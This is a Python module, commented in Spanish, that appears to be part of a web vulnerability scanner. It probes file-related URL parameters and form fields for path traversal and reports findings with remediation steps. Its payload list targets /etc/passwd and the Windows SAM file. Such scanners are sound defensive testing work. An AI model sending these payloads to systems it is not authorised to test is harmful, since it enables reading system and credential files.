"""
Scanner de Path Traversal
"""
from typing import List, Dict, Any
from ..base import BaseScanner, Severity
import requests
from urllib.parse import urlencode


class PathTraversalScanner(BaseScanner):
	"""Escanea vulnerabilidades de Path Traversal"""
	
	def __init__(self, level: str = "intermediate"):
		super().__init__(level)
		
		# Payloads de path traversal
		self.payloads = [
			'../../../etc/passwd',
			'..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
			'....//....//....//etc/passwd',
			'%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
			'..%2f..%2f..%2fetc%2fpasswd',
			'....\\\\....\\\\....\\\\windows\\\\system32\\\\config\\\\sam',
		]
		
		# Indicadores de éxito
		self.success_indicators = [
			'root:', '/bin/bash', '/bin/sh', '[boot loader]',
			'[fonts]', '127.0.0.1', 'localhost'
		]
	
	def scan(self, endpoint: Dict[str, Any]) -> List[Dict[str, Any]]:
		"""Escanea vulnerabilidades de Path Traversal"""
		findings = []
		url = endpoint.get('url', '')
		url_params = endpoint.get('url_params', [])
		forms = endpoint.get('forms', [])
		
		# Parámetros que comúnmente aceptan nombres de archivos
		file_param_names = ['file', 'path', 'filename', 'document', 'page', 'include', 'template']
		
		# Probar parámetros de URL
		for param in url_params:
			if any(name in param.lower() for name in file_param_names):
				for payload in self.payloads:
					vulnerable = self._test_parameter(url, param, payload)
					if vulnerable:
						findings.append(self.create_finding(
							title="🚨 Path Traversal (Directory Traversal) Vulnerability",
							description=(
								f"⚠️ VULNERABILIDAD ALTA: El parámetro '{param}' es vulnerable a Path Traversal.\n\n"
								f"📋 DETALLES:\n"
								f"• Parámetro: {param}\n"
								f"• Payload: {payload}\n"
								f"• Riesgo: ALTO - Acceso a archivos fuera del directorio permitido\n\n"
								f"🔍 IMPACTO:\n"
								f"• Lectura de archivos del sistema\n"
								f"• Acceso a archivos de configuración\n"
								f"• Exposición de código fuente\n"
								f"• Posible escalada a RCE\n\n"
								f"💡 SOLUCIÓN:\n"
								f"1. Valida y sanitiza nombres de archivos\n"
								f"2. Usa whitelist de archivos permitidos\n"
								f"3. Normaliza rutas antes de usarlas\n"
								f"4. Usa rutas absolutas con base directory fijo"
							),
							severity=Severity.HIGH,
							url=url,
							evidence=f"Parámetro: {param}, Payload: {payload}",
							recommendation="Implementa validación estricta de rutas y sanitización de nombres de archivos."
						))
						break
		
		# Probar campos de formularios
		for form in forms:
			form_url = form.get('action', url)
			method = form.get('method', 'GET')
			fields = form.get('fields', [])
			
			for field in fields:
				field_name = field.get('name', '').lower()
				if any(name in field_name for name in file_param_names):
					for payload in self.payloads:
						vulnerable = self._test_form_field(form_url, method, field.get('name', ''), payload)
						if vulnerable:
							findings.append(self.create_finding(
								title="🚨 Path Traversal in Form",
								description=f"El campo '{field.get('name', '')}' es vulnerable a Path Traversal.",
								severity=Severity.HIGH,
								url=form_url,
								evidence=f"Campo: {field.get('name', '')}, Payload: {payload}",
								recommendation="Valida y sanitiza nombres de archivos en formularios."
							))
							break
		
		return findings
	
	def _test_parameter(self, url: str, param: str, payload: str) -> bool:
		"""Prueba path traversal en un parámetro"""
		try:
			params = {param: payload}
			response = requests.get(url, params=params, timeout=5, allow_redirects=False)
			
			response_text = response.text.lower()
			return any(indicator in response_text for indicator in self.success_indicators)
		except Exception:
			return False
	
	def _test_form_field(self, form_url: str, method: str, field_name: str, payload: str) -> bool:
		"""Prueba path traversal en un campo de formulario"""
		try:
			data = {field_name: payload}
			
			if method.upper() == 'POST':
				response = requests.post(form_url, data=data, timeout=5, allow_redirects=False)
			else:
				response = requests.get(form_url, params=data, timeout=5, allow_redirects=False)
			
			response_text = response.text.lower()
			return any(indicator in response_text for indicator in self.success_indicators)
		except Exception:
			return False


